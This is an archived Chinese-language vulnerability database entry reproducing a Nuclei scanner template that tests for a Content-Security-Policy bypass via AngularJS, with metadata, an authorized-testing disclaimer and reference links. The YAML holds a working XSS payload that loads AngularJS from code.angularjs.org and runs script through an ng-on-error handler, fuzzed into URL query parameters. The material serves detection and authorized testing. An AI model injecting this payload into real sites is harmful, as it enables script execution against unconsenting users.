---
title: 'angularjs-code-csp-bypass: Content-Security-Policy Bypass - AngularJS Code'
cve: ''
severity: 中危
type: ''
vendor: ''
product: angularjs
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/angularjs-code-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/TZ_unzutCRaFIPUj-AdyS1lEBneUXR_w10McTTK2J377jvwDkMvH9ObvPjaveL5dG-z-BNcyGzL_fzexGhMQJpVKda5qL-pTCpEjtOKlZS6Rlom53uRQBKfw
references:
- https://portswigger.net/research/angularjs-csp-bypass-in-56-characters
- https://portswigger.net/research/ambushed-by-angularjs-a-hidden-csp-bypass-in-piwik-pro
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques/blob/main/README.md
- https://www.cobalt.io/blog/csp-and-bypasses
- https://lazyhackers.in/article/csp-bypass-jsonp-angularjs-trusted-domains
- https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-and-csp
- https://blog.huli.tw/2022/09/01/en/angularjs-csp-bypass-cdnjs/
- https://security.snyk.io/vuln/SNYK-DOTNET-ANGULARJS-10771086
- https://www.linkedin.com/posts/ravi-solanki-876089132_xss-cspbypass-bugbounty-activity-7359444208027430913-3u9Q
---

# angularjs-code-csp-bypass: Content-Security-Policy Bypass - AngularJS Code

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TZ_unzutCRaFIPUj-AdyS1lEBneUXR_w10McTTK2J377jvwDkMvH9ObvPjaveL5dG-z-BNcyGzL_fzexGhMQJpVKda5qL-pTCpEjtOKlZS6Rlom53uRQBKfw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：angularjs
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: angularjs-code-csp-bypass

info:
  name: Content-Security-Policy Bypass - AngularJS Code
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,angularjs-code,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "angularjs.org"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: angularjs_code_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://code.angularjs.org/1.8.2/angular.min.js"></script><div ng-app><img src=x ng-on-error="window=$event.target.ownerDocument.defaultView;window.alert(window.origin);">'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "angularjs_code_csp_xss == true"
# digest: 490a0046304402204b47274e427eeff93c41e31bd364259a45f074cb50c0fa71f49af097926b7d8802202201544f2ccdb9c0f008c5f4effcd65a8cded9bc3002107e7b86a10865aea689:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_angularjs-code-csp-bypass-content-security-policy-bypass-angularjs-code.yaml`](../../pocs/2025/2025_angularjs-code-csp-bypass-content-security-policy-bypass-angularjs-code.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/angularjs-code-csp-bypass.yaml
- https://portswigger.net/research/angularjs-csp-bypass-in-56-characters
- https://portswigger.net/research/ambushed-by-angularjs-a-hidden-csp-bypass-in-piwik-pro
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques/blob/main/README.md
- https://www.cobalt.io/blog/csp-and-bypasses
- https://lazyhackers.in/article/csp-bypass-jsonp-angularjs-trusted-domains
- https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection/lab-angular-sandbox-escape-and-csp
- https://blog.huli.tw/2022/09/01/en/angularjs-csp-bypass-cdnjs/
- https://security.snyk.io/vuln/SNYK-DOTNET-ANGULARJS-10771086
- https://www.linkedin.com/posts/ravi-solanki-876089132_xss-cspbypass-bugbounty-activity-7359444208027430913-3u9Q
